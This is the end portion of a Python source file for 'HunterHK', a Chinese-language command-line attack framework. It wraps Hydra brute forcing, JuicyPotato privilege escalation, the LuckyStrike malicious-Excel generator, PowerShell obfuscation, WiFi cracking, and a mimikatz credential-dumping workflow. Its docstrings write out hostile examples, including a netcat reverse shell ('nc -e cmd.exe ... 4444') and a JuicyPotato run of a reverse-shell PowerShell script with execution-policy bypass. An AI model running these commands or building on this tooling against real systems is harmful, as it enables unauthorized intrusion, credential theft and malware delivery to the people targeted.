            print(f"\n[!] 执行失败: {result.get('error', result.get('stderr', ''))}")
    
    def do_hydra(self, arg):
        """运行THC-Hydra暴力破解
        用法: hydra <目标> <服务> [选项]
        示例: hydra 192.168.1.100 ssh -l admin -P rockyou.txt
              hydra 192.168.1.100 rdp -L users.txt -P passwords.txt
              hydra 192.168.1.100 smb -l admin -p password
        支持服务: ssh, ftp, smb, rdp, mssql, mysql, postgres, telnet, smtp, pop3, imap
        """
        if not self._ensure_tools():
            return
        
        args = arg.strip().split()
        if len(args) < 2:
            print("[!] 用法: hydra <目标> <服务> [选项]")
            print("\n支持服务: ssh, ftp, smb, rdp, mssql, mysql, postgres, telnet, smtp, pop3, imap")
            return
        
        target = args[0]
        service = args[1]
        options = args[2:] if len(args) > 2 else []
        
        print(f"\n[*] 运行 THC-Hydra 对 {target} ({service})...")
        
        result = self.tools.run_hydra(target, service, options=options)
        
        if result.get('success'):
            print(f"\n{result.get('stdout', '')}")
        else:
            print(f"\n[!] 执行失败: {result.get('error', result.get('stderr', ''))}")
    
    def do_juicypotato(self, arg):
        """运行JuicyPotato提权
        用法: juicypotato [选项]
        示例: juicypotato
              juicypotato -c "{4991d34b-80a1-4291-83b6-3328366b9097}" -p "cmd.exe /c whoami"
              juicypotato -t t -p "cmd.exe /c whoami" -l 6666
              juicypotato -t * -p "powershell -ep bypass -file reverse.ps1" -l 7777
              juicypotato -test -c "{4991d34b-80a1-4291-83b6-3328366b9097}"
        
        必需参数 (JuicyPotato官方要求):
          -t <mode>  进程创建模式: t=CreateProcessWithTokenW, u=CreateProcessAsUser, *=两种都尝试
          -p <prog>  要执行的程序
        
        可选参数:
          -c <clsid> COM对象CLSID (默认BITS:{4991d34b-80a1-4291-83b6-3328366b9097})
          -l <port>  COM监听端口 (默认6666)
          -test      仅测试CLSID模式 (不执行提权)
        
        注意: 需要SeImpersonatePrivilege或SeAssignPrimaryTokenPrivilege权限
        """
        if not self._ensure_tools():
            return
        
        args = arg.strip()
        
        # 测试模式
        if "-test" in args:
            import re
            clsid_match = re.search(r'-c\s+"([^"]+)"', args)
            clsid = clsid_match.group(1) if clsid_match else "{4991d34b-80a1-4291-83b6-3328366b9097}"
            
            port_match = re.search(r'-l\s+(\d+)', args)
            com_port = int(port_match.group(1)) if port_match else 6666
            
            print(f"[*] 测试CLSID: {clsid}")
            print(f"[*] COM端口: {com_port}")
            
            result = self.tools.run_juicypotato_test(clsid, com_port)
            
            if result.get('success'):
                print(f"\n{result.get('stdout', '')}")
            else:
                print(f"\n[!] 测试失败: {result.get('error', result.get('stderr', ''))}")
            return
        
        # 解析参数
        import re
        mode_match = re.search(r'-t\s+([tu*])', args)
        prog_match = re.search(r'-p\s+"([^"]+)"', args)
        clsid_match = re.search(r'-c\s+"([^"]+)"', args)
        port_match = re.search(r'-l\s+(\d+)', args)
        
        createprocess_mode = mode_match.group(1) if mode_match else "*"
        command = prog_match.group(1) if prog_match else "cmd.exe /c whoami"
        clsid = clsid_match.group(1) if clsid_match else "{4991d34b-80a1-4291-83b6-3328366b9097}"
        com_port = int(port_match.group(1)) if port_match else 6666
        
        print(f"[*] 进程创建模式: {createprocess_mode}")
        print(f"[*] CLSID: {clsid}")
        print(f"[*] COM端口: {com_port}")
        print(f"[*] 执行命令: {command}")
        print(f"\n[*] 运行 JuicyPotato 提权...")
        print("[!] 注意: 需要SeImpersonatePrivilege或SeAssignPrimaryTokenPrivilege权限")
        
        result = self.tools.run_juicypotato(
            clsid=clsid,
            command=command,
            createprocess_mode=createprocess_mode,
            com_port=com_port
        )
        
        if result.get('success'):
            print(f"\n{result.get('stdout', '')}")
        else:
            print(f"\n[!] 执行失败: {result.get('error', result.get('stderr', ''))}")
    
    def do_luckystrike(self, arg):
        """运行LuckyStrike - Excel文档感染框架
        
        LuckyStrike允许你创建包含恶意payload的Excel文档。
        
        用法: luckystrike
        
        功能说明:
        1. Payload Options - 管理payload (shell命令/PowerShell脚本/可执行文件)
        2. Catalog Options - 管理payload数据库 (可共享给团队)
        3. File Options - 生成感染的.xls文档
        
        Infection Types:
        - Shell Command: Wscript.Shell / Metadata嵌入
        - PowerShell: CellEmbed / CellEmbedNonBase64 / CellEmbed-Encrypted(RC4加密)
        - Executable: Certutil / SaveToDisk / ReflectivePEInjection
        
        注意: 启动后在新窗口中使用菜单交互操作
        """
        if not self._ensure_tools():
            return
        
        print("\n[*] 启动 LuckyStrike Excel文档感染框架...")
        print("[*] 请在新打开的窗口中使用菜单交互操作")
        print("\n快速指南:")
        print("  1. 选择 '2. Catalog Options' 添加payload")
        print("  2. 选择 '1. Payload Options' 选择payload和infection type")
        print("  3. 选择 '3. File Options' 生成恶意.xls文件")
        print("\n[!] 生成的文件保存在 ./luckystrike/payloads/ 目录")
        
        result = self.tools.run_luckystrike()
        
        if result.get('success'):
            print(f"\n[+] {result.get('message', 'LuckyStrike已启动')}")
        else:
            print(f"\n[!] 启动失败: {result.get('error', '未知错误')}")
    
    def do_obfuscate(self, arg):
        """使用Invoke-Obfuscation混淆PowerShell脚本
        
        Invoke-Obfuscation是一个PowerShell v2.0+兼容的命令和脚本混淆器。
        
        用法:
          obfuscate                                    - 启动交互式菜单
          obfuscate <脚本路径> [混淆类型] [输出路径]    - 直接混淆
        
        支持的混淆层:
        - TOKEN: 令牌级混淆 (TOKEN\ALL\1, TOKEN\COMMAND\1, TOKEN\VARIABLE\1, etc.)
        - AST: 抽象语法树混淆 (PS3.0+, AST\ALL, AST\ScriptBlockAst, etc.)
        - STRING: 字符串混淆 (STRING\1 连接, STRING\2 重排, STRING\3 反转)
        - ENCODING: 编码/加密 (ENCODING\1 ASCII, \2 Hex, \3 Octal, \4 Binary, \5 SecureString, \6 BXOR, \7 Special, \8 Whitespace)
        - COMPRESS: 压缩 (COMPRESS\1 转一行并压缩)
        - LAUNCHER: 启动技术 (LAUNCHER\PS, \CMD, \WMIC, \RUNDLL, \VAR+, \STDIN+, \CLIP+, etc.)
        
        示例:
          obfuscate                                    # 交互式菜单
          obfuscate C:\scripts\payload.ps1             # 默认混淆
          obfuscate C:\scripts\payload.ps1 TOKEN\ALL\1 # Token混淆
          obfuscate C:\scripts\payload.ps1 ENCODING\1 C:\scripts\out.ps1
        """
        if not self._ensure_tools():
            return
        
        args = arg.strip().split()
        
        # 无参数: 启动交互式菜单
        if len(args) < 1:
            print("\n[*] 启动 Invoke-Obfuscation PowerShell混淆框架...")
            print("[*] 请在新打开的窗口中使用交互式菜单操作")
            print("\n快速指南:")
            print("  1. SET SCRIPTPATH <脚本路径> 或 SET SCRIPTBLOCK <代码>")
            print("  2. 选择混淆层: TOKEN, AST, STRING, ENCODING, COMPRESS, LAUNCHER")
            print("  3. 选择具体技术 (如 TOKEN\ALL\1)")
            print("  4. OUTFILE <输出路径> 保存, COPY 复制到剪贴板")
            print("\n[!] 建议启用Module/ScriptBlock/Transcription日志进行蓝队检测")
            
            result = self.tools.run_invoke_obfuscation(interactive=True)
            
            if result.get('success'):
                print(f"\n[+] Invoke-Obfuscation已启动")
            else:
                print(f"\n[!] 启动失败: {result.get('error', '未知错误')}")
            return
        
        # 有参数: 直接混淆
        script_path = args[0]
        obfuscation_type = args[1] if len(args) > 1 else "TOKEN\\ALL\\1"
        output_path = args[2] if len(args) > 2 else ""
        
        print(f"\n[*] 运行 Invoke-Obfuscation...")
        print(f"    脚本: {script_path}")
        print(f"    类型: {obfuscation_type}")
        if output_path:
            print(f"    输出: {output_path}")
        
        result = self.tools.run_invoke_obfuscation(
            script_path=script_path,
            obfuscation_type=obfuscation_type,
            output_path=output_path,
            interactive=False
        )
        
        if result.get('success'):
            print(f"\n{result.get('stdout', '')}")
            if output_path:
                print(f"\n[+] 混淆脚本已保存: {output_path}")
        else:
            print(f"\n[!] 执行失败: {result.get('error', result.get('stderr', ''))}")
    
    def do_aircrack(self, arg):
        """运行Aircrack-ng破解WiFi密码
        用法: aircrack <捕获文件> [选项]
        示例: aircrack capture.cap -w rockyou.txt
              aircrack capture.cap -b 00:11:22:33:44:55 -w wordlist.txt
        抓包: airodump <接口> [选项]
        示例: airodump wlan0mon --bssid 00:11:22:33:44:55 -c 6 -w capture
        """
        if not self._ensure_tools():
            return
        
        args = arg.strip().split()
        if not args:
            print("[!] 用法: aircrack <捕获文件> [选项]")
            print("       airodump <接口> [选项]")
            return
        
        if args[0] == "airodump":
            if len(args) < 2:
                print("[!] 用法: airodump <接口> [选项]")
                return
            
            interface = args[1]
            options = args[2:] if len(args) > 2 else []
            
            print(f"\n[*] 运行 Airodump-ng 在 {interface}...")
            
            result = self.tools.run_airdump(interface, options)
        else:
            capture_file = args[0]
            options = args[1:] if len(args) > 1 else []
            
            print(f"\n[*] 运行 Aircrack-ng 破解 {capture_file}...")
            
            result = self.tools.run_aircrack_ng(capture_file, options=options)
        
        if result.get('success'):
            print(f"\n{result.get('stdout', '')}")
        else:
            print(f"\n[!] 执行失败: {result.get('error', result.get('stderr', ''))}")
    
    def do_nc(self, arg):
        """运行Netcat
        用法: nc <目标> <端口> [选项]
        示例: nc 192.168.1.100 4444
              nc -e cmd.exe 192.168.1.100 4444  (反弹shell)
              nc -lvp 4444  (监听端口)
              nc -lvp 4444 > output.txt  (接收文件)
        """
        if not self._ensure_tools():
            return
        
        args = arg.strip().split()
        if not args:
            print("[!] 用法: nc <目标> <端口> [选项]")
            print("       nc -lvp <端口>  (监听)")
            return
        
        # 检查是否是监听模式
        if "-l" in args or "--listen" in args:
            # 查找端口
            port = None
            for i, a in enumerate(args):
                if a in ["-p", "--port"] and i + 1 < len(args):
                    port = int(args[i + 1])
                    break
                elif a.isdigit():
                    port = int(a)
                    break
            
            if not port:
                print("[!] 监听模式需要指定端口: nc -lvp <端口>")
                return
            
            options = [a for a in args if a not in ["-l", "-v", "-p", "--listen", "--verbose", "--port", str(port)]]
            
            print(f"\n[*] 运行 Netcat 监听端口 {port}...")
            
            result = self.tools.run_netcat_listen(port, options)
        else:
            if len(args) < 2:
                print("[!] 用法: nc <目标> <端口> [选项]")
                return
            
            target = args[0]
            port = int(args[1])
            options = args[2:] if len(args) > 2 else []
            
            print(f"\n[*] 运行 Netcat 连接 {target}:{port}...")
            
            result = self.tools.run_netcat(target, port, options)
        
        if result.get('success'):
            print(f"\n{result.get('stdout', '')}")
        else:
            print(f"\n[!] 执行失败: {result.get('error', result.get('stderr', ''))}")
    
    def do_credential_attack(self, arg):
        """执行自动化凭证攻击工作流
        用法: credential_attack [目标]
        示例: credential_attack 192.168.1.100
        """
        if not self._ensure_tools():
            return
        
        target = arg.strip() or self.target
        if not target:
            print("[!] 请先设置目标: set target <IP>")
            return
        
        print("\n" + "="*60)
        print("  自动化凭证攻击工作流")
        print("="*60)
        
        workflow = self.tools.get_credential_attack_workflow()
        
        for i, step in enumerate(workflow['steps'], 1):
            print(f"\n  [{i}/{len(workflow['steps'])}] {step['name']}")
            print(f"      {step['description']}")
            
            if step['tool'] == 'mimikatz':
                print("      [*] 尝试从LSASS提取凭证...")
                result = self.tools.run_mimikatz(step['commands'])
                if result.get('stdout'):
                    print(f"      {result['stdout'][:500]}")
            
            elif step['tool'] == 'crackmapexec':
                if self.credentials:
                    print(f"      [*] 使用 {len(self.credentials)} 个凭证进行横向移动...")
                    for cred in self.credentials[:5]:
                        print(f"          - {cred}")
                else:
                    print("      [*] 跳过: 没有可用凭证")
            
            elif step['tool'] in ['hashcat', 'john']:
                print("      [*] 等待哈希文件进行破解...")
        
        print("\n[+] 凭证攻击工作流完成")
    
    def do_show(self, arg):
        """显示当前配置和状态
        用法: show
        """
        if RICH_AVAILABLE:
            table = Table(title="当前配置", box=box.ROUNDED)
            table.add_column("配置项", style="cyan")
            table.add_column("值", style="white")
            
            table.add_row("目标", self.target or "[dim]未设置[/]")
            table.add_row("端口", self.ports or "[dim]默认[/]")
            table.add_row("当前活动", self.current_campaign.name if self.current_campaign else "[dim]无[/]")
            table.add_row("扫描结果", "[green]有[/]" if self.scan_results else "[dim]无[/]")
            table.add_row("漏洞数量", str(len(self.vulnerabilities)))
            table.add_row("利用结果", str(len(self.exploit_results)))
            
            console.print(table)
        else:
            print("\n当前配置:")
            print(f"  目标: {self.target or '未设置'}")
            print(f"  端口: {self.ports or '默认'}")
            print(f"  当前活动: {self.current_campaign.name if self.current_campaign else '无'}")
            print(f"  扫描结果: {'有' if self.scan_results else '无'}")
            print(f"  漏洞数量: {len(self.vulnerabilities)}")
            print(f"  利用结果: {len(self.exploit_results)}")
        print()
    
    def do_config(self, arg):
        """查看或编辑配置
        用法: config show
              config set <键> <值>
        示例: config show
              config set deepseek.api_key your_key
        """
        args = arg.strip().split()
        if len(args) < 1:
            print("[!] 用法: config <show|set> [键] [值]")
            return
        
        action = args[0].lower()
        
        if action == "show":
            print("\n当前配置:")
            print(json.dumps(self.config.config, indent=2, ensure_ascii=False))
        elif action == "set":
            if len(args) < 3:
                print("[!] 用法: config set <键> <值>")
                return
            key = args[1]
            value = args[2]
            self.config.set(key, value)
            self.config.save_config()
            print(f"[+] 配置已保存: {key} = {value}")
        else:
            print(f"[!] 未知操作: {action}")
    
    def do_quit(self, arg):
        """退出程序"""
        print("\n[+] 感谢使用 HunterHK!")
        return True
    
    def do_exit(self, arg):
        """退出程序"""
        return self.do_quit(arg)
    
    def do_clear(self, arg):
        """清屏"""
        import os
        os.system('cls' if os.name == 'nt' else 'clear')
    
    # ==================== ML Commands ====================
    
    def do_ml_train(self, arg):
        """训练ML模型: ml_train [all|vuln|attack|anomaly|risk] [--samples N]"""
        from hunterhk.modules.ml.train_models import ModelTrainer
        
        args = arg.split()
        model_type = args[0] if args else 'all'
        
        trainer = ModelTrainer()
        
        if model_type == 'all':
            print("[*] 训练所有ML模型...")
            results = trainer.train_all_models()
            print(f"[+] 训练完成!")
        elif model_type == 'vuln':
            samples = 2000
            if '--samples' in args:
                idx = args.index('--samples')
                if idx + 1 < len(args):
                    samples = int(args[idx + 1])
            print(f"[*] 训练漏洞分类器 ({samples} 样本)...")
            result = trainer.train_vulnerability_classifier(samples)
            print(f"[+] 准确率: {result.get('accuracy', 0):.4f}")
        elif model_type == 'attack':
            print("[*] 训练攻击路径预测器...")
            result = trainer.train_attack_path_predictor()
            print(f"[+] 准确率: {result.get('accuracy', 0):.4f}")
        elif model_type == 'anomaly':
            print("[*] 训练异常检测器...")
            result = trainer.train_anomaly_detector()
            print(f"[+] 异常检测完成")
        elif model_type == 'risk':
            print("[*] 训练风险评分预测器...")
            result = trainer.train_risk_predictor()
            print(f"[+] R² 分数: {result.get('r2', 0):.4f}")
        else:
            print(f"[!] 未知模型类型: {model_type}")
            print("    可用: all, vuln, attack, anomaly, risk")
    
    def do_ml_demo(self, arg):
        """运行ML演示"""
        from hunterhk.modules.ml.train_models import ModelTrainer
        
        trainer = ModelTrainer()
        trainer.demo_prediction()
    
    def do_ml_analyze(self, arg):
        """使用ML分析扫描结果: ml_analyze"""
        if not self.scan_results:
            print("[!] 请先执行扫描")
            return
        
        try:
            from hunterhk.modules.ml.security_ml import SecurityMLManager
            
            ml_manager = SecurityMLManager()
            ml_manager.load_all_models()
            
            print("[*] 使用ML分析扫描结果...")
            analysis = ml_manager.analyze_target(self.scan_results)
            
            print(f"\n{'='*60}")
            print(f"ML分析报告 - {analysis['target']}")
            print(f"{'='*60}")
            
            # 漏洞分析
            vuln_analysis = analysis.get('vulnerability_analysis', {})
            if vuln_analysis:
                print(f"\n[漏洞分类]")
                summary = vuln_analysis.get('summary', {})
                print(f"  类别分布: {summary.get('category_distribution', {})}")
                print(f"  严重程度: {summary.get('severity_distribution', {})}")
            
            # 攻击路径
            path_analysis = analysis.get('attack_path_analysis', {})
            if path_analysis:
                paths = path_analysis.get('predicted_paths', [])
                print(f"\n[攻击路径预测] (Top 5)")
                for i, path in enumerate(paths[:5]):
                    print(f"  {i+1}. {path['vulnerability']} -> {path['target']}:{path['port']}")
                    print(f"     概率: {path['probability']:.2%}")
            
            # 风险评估
            risk = analysis.get('risk_assessment', {})
            if risk:
                print(f"\n[风险评估]")
                print(f"  风险评分: {risk.get('risk_score', 0):.2f}/100")
                print(f"  风险等级: {risk.get('risk_level', 'unknown').upper()}")
                for factor in risk.get('risk_factors', []):
                    print(f"  - {factor['description']}")
            
            # 凭证分析
            cred = analysis.get('credential_analysis', {})
            if cred:
                print(f"\n[凭证分析]")
                print(f"  分析凭证: {cred.get('total_analyzed', 0)}")
                print(f"  弱凭证: {cred.get('weak_credentials', 0)} ({cred.get('weak_rate', 0):.2%})")
                reused = cred.get('reused_credentials', [])
                if reused:
                    print(f"  复用凭证组: {len(reused)}")
            
            print(f"\n[+] ML分析完成!")
            
        except Exception as e:
            print(f"[!] ML分析失败: {e}")
    
    def do_ml_predict_vuln(self, arg):
        """预测单个漏洞: ml_predict_vuln <name> <cvss> <port> <service>"""
        try:
            from hunterhk.modules.ml.security_ml import VulnerabilityClassifier
            
            args = arg.split()
            if len(args) < 4:
                print("[!] 用法: ml_predict_vuln <name> <cvss> <port> <service>")
                print("    示例: ml_predict_vuln MS17-010 9.8 445 smb")
                return
            
            name, cvss, port, service = args[0], float(args[1]), int(args[2]), args[3]
            
            classifier = VulnerabilityClassifier()
            classifier._load_models()
            
            vuln_data = {
                'name': name,
                'cvss_score': cvss,
                'port': port,
                'service': service,
                'is_remote': True,
                'requires_auth': False,
                'has_exploit': True,
                'is_zero_day': False,
                'epss_score': 0.8,
                'network_complexity': 3.0,
                'attack_complexity': 2.0
            }
            
            prediction = classifier.predict(vuln_data)
            
            print(f"\n[漏洞预测结果]")
            print(f"  漏洞: {prediction['vulnerability']}")
            print(f"  预测类别: {prediction['predicted_category']}")
            print(f"  置信度: {prediction['confidence']:.2%}")
            print(f"  建议:")
            for rec in prediction.get('recommendations', []):
                print(f"    {rec}")
                
        except Exception as e:
            print(f"[!] 预测失败: {e}")
    
    def do_ml_check_password(self, arg):
        """检查密码强度: ml_check_password <password>"""
        if not arg:
            print("[!] 用法: ml_check_password <password>")
            return
        
        try:
            from hunterhk.modules.ml.security_ml import CredentialPatternAnalyzer
            
            analyzer = CredentialPatternAnalyzer()
            result = analyzer.analyze_password(arg)
            
            print(f"\n[密码强度分析]")
            print(f"  长度: {result['length']}")
            print(f"  强度分数: {result['strength_score']}/100")
            print(f"  强度等级: {result['strength_level'].upper()}")
            print(f"  大写字母: {'[OK]' if result['has_uppercase'] else '[FAIL]'}")
            print(f"  小写字母: {'[OK]' if result['has_lowercase'] else '[FAIL]'}")
            print(f"  数字: {'[OK]' if result['has_digit'] else '[FAIL]'}")
            print(f"  特殊字符: {'[OK]' if result['has_special'] else '[FAIL]'}")
            
            if result['patterns_found']:
                print(f"  发现模式:")
                for p in result['patterns_found']:
                    print(f"    - {p['name']} ({p['severity']}): {p['description']}")
            
            if result['recommendations']:
                print(f"  建议:")
                for rec in result['recommendations']:
                    print(f"    - {rec}")
                    
        except Exception as e:
            print(f"[!] 分析失败: {e}")
    
    def emptyline(self):
        """空行处理"""
        pass
    
    def default(self, line):
        """未知命令处理"""
        print(f"[!] 未知命令: {line}")
        print("输入 'help' 查看可用命令")


def verify_key_prompt(key_manager) -> bool:
    """密钥验证提示
    
    Returns:
        验证是否通过
    """
    if RICH_AVAILABLE:
        console.print("\n[bold yellow][SECURITY] HunterHK 安全验证[/bold yellow]")
        console.print("[dim]请输入启动密钥以继续[/dim]\n")
        
        max_attempts = 3
        for attempt in range(1, max_attempts + 1):
            key = Prompt.ask(f"[cyan]密钥 (尝试 {attempt}/{max_attempts})[/cyan]", password=True)
            
            if key_manager.verify_key(key):
                console.print("\n[bold green][OK] 验证成功！[/bold green]\n")
                key_manager.mark_as_used()
                return True
            else:
                if attempt < max_attempts:
                    console.print(f"[red][ERROR] 密钥错误，请重试[/red]\n")
                else:
                    console.print(f"\n[bold red][ERROR] 验证失败次数过多，程序退出[/bold red]\n")
        
        return False
    else:
        print("\n" + "="*60)
        print("  [SECURITY] HunterHK 安全验证")
        print("="*60)
        print("请输入启动密钥以继续\n")
        
        max_attempts = 3
        for attempt in range(1, max_attempts + 1):
            key = input(f"密钥 (尝试 {attempt}/{max_attempts}): ").strip()
            
            if key_manager.verify_key(key):
                print("\n[+] 验证成功！\n")
                key_manager.mark_as_used()
                return True
            else:
                if attempt < max_attempts:
                    print("[!] 密钥错误，请重试\n")
                else:
                    print("\n[!] 验证失败次数过多，程序退出\n")
        
        return False


def main():
    """主函数 - 首次启动生成密钥并发送，后续启动直接进入CLI"""
    from hunterhk.core.key_manager import KeyManager
    
    # 初始化密钥管理器
    key_manager = KeyManager()
    
    # 检查是否已有密钥
    current_key = key_manager.load_key()
    
    if not current_key:
        # 首次启动：生成新密钥并发送到虚拟机
        if RICH_AVAILABLE:
            console.print("\n[bold cyan][KEY] 首次启动 - 生成启动密钥[/bold cyan]\n")
        else:
            print("\n[+] 首次启动 - 生成启动密钥\n")
        
        key = key_manager.generate_key(length=100, group_size=4)
        key_manager.save_key(key)
        
        # 不显示密钥，提示用户从虚拟机获取
        if RICH_AVAILABLE:
            console.print("[bold yellow]密钥已生成并发送到虚拟机[/bold yellow]")
            console.print("[dim]请从 /home/hk/keycode/ 目录获取密钥[/dim]\n")
        else:
            print("[*] 密钥已生成并发送到虚拟机")
            print("请从 /home/hk/keycode/ 目录获取密钥\n")
        
        # 尝试发送到远程服务器
        try:
            from hunterhk.core.key_manager import auto_send_key_to_ubuntu
            from hunterhk.core.secure_config import load_vm_config

            # 从加密配置加载虚拟机信息
            vm_config = load_vm_config()
            if not vm_config:
                if RICH_AVAILABLE:
                    console.print("[bold yellow][WARN] 未找到虚拟机配置[/bold yellow]")
                    console.print("[dim]请先运行 setup_ssh.py 配置虚拟机连接:[/dim]")
                    console.print("[dim]  python setup_ssh.py <主机IP> <用户名> <密码> [远程目录][/dim]")
                else:
                    print("[!] 未找到虚拟机配置")
                    print("请先运行: python setup_ssh.py <主机IP> <用户名> <密码> [远程目录]")
                # 不返回 False，允许用户继续进入 CLI
                if not verify_key_prompt(key_manager):
                    sys.exit(1)
                shell = HunterHKShell()
                shell.cmdloop()
                return

            UBUNTU_HOST = vm_config.get("vm_host", "")
            UBUNTU_USER = vm_config.get("vm_username", "")
            SSH_KEY_CONTENT = vm_config.get("vm_ssh_key", "")
            VM_PASSWORD = vm_config.get("vm_password", "")

            if not UBUNTU_HOST or not UBUNTU_USER:
                if RICH_AVAILABLE:
                    console.print("[bold red][ERROR] 虚拟机配置不完整[/bold red]")
                else:
                    print("[!] 虚拟机配置不完整")
                return False

            # 创建临时密钥文件
            import tempfile
            temp_key_file = None
            if SSH_KEY_CONTENT:
                temp_key_file = tempfile.NamedTemporaryFile(mode='w', delete=False, suffix='_ssh_key')
                temp_key_file.write(SSH_KEY_CONTENT)
                temp_key_file.close()
                # 设置正确的文件权限（仅所有者可读写）
                import os
                os.chmod(temp_key_file.name, 0o600)

            if RICH_AVAILABLE:
                console.print(f"\n[dim]正在发送密钥到 {UBUNTU_HOST}...[/dim]")
                if VM_PASSWORD:
                    console.print("[dim]认证策略: 私钥优先 + 密码回退[/dim]")
            else:
                print(f"\n[*] 正在发送密钥到 {UBUNTU_HOST}...")

            # 发送密钥（私钥优先，密码回退）
            success = auto_send_key_to_ubuntu(
                key=key,
                host=UBUNTU_HOST,
                username=UBUNTU_USER,
                password=VM_PASSWORD or None,
                remote_path="/home/hk/keycode",
                key_filename=temp_key_file.name if temp_key_file else None
            )

            # 清理临时文件
            if temp_key_file and os.path.exists(temp_key_file.name):
                os.unlink(temp_key_file.name)

            if success:
                if RICH_AVAILABLE:
                    console.print("[bold green][OK] 密钥已成功发送到虚拟机[/bold green]")
                else:
                    print("[+] 密钥已成功发送到虚拟机")
            else:
                if RICH_AVAILABLE:
                    console.print("[bold yellow][WARN] 密钥发送失败，请手动复制[/bold yellow]")
                else:
                    print("[!] 密钥发送失败，请手动复制")
        except Exception as e:
            if RICH_AVAILABLE:
                console.print(f"[bold red][ERROR] 发送密钥时出错: {e}[/bold red]")
            else:
                print(f"[!] 发送密钥时出错: {e}")
        
        # 首次启动需要验证密钥
        if not verify_key_prompt(key_manager):
            sys.exit(1)
    else:
        # 后续启动：直接进入CLI，不需要密钥验证
        if RICH_AVAILABLE:
            console.print("\n[dim]HunterHK 启动中...[/dim]\n")
        else:
            print("\n[*] HunterHK 启动中...\n")
    
    # 直接启动 CLI，不需要密钥验证
    shell = HunterHKShell()
    shell.cmdloop()


if __name__ == "__main__":
    main()
